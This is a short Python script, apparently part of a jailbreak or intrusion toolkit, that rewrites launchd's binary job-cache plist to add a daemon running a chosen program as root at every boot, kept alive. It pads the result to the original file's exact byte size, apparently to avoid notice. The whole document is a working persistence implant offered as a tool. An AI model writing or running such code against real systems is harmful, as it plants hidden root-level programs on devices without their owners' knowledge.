#!/usr/bin/env python3
"""One of our programs in launchd's job cache: add-job.py IN.plist OUT.plist NAME [ARGS]   (starts /private/var/sweet-NAME as root)"""
import os, plistlib, sys

src, dst, name = sys.argv[1:4]
p = plistlib.load(open(src, 'rb'))
prog = '/private/var/sweet-' + name
p['LaunchDaemons']['/System/Library/LaunchDaemons/sweet.%s.plist' % name] = {
    'Label': 'sweet.' + name, 'ProgramArguments': [prog] + sys.argv[4:], 'RunAtLoad': True, 'KeepAlive': True, 'UserName': 'root',
    'ProcessType': 'Interactive'}
size = os.path.getsize(src)
p['SweetPad'] = ''
n = len(plistlib.dumps(p, fmt=plistlib.FMT_BINARY))
for pad in range(max(0, size - n - 8), max(0, size - n) + 1):       # the same size where it fits
    p['SweetPad'] = 'x' * pad
    out = plistlib.dumps(p, fmt=plistlib.FMT_BINARY)
    if len(out) == size:
        break
open(dst, 'wb').write(out)
print('%d jobs, %d -> %d bytes' % (len(p['LaunchDaemons']), size, len(out)))
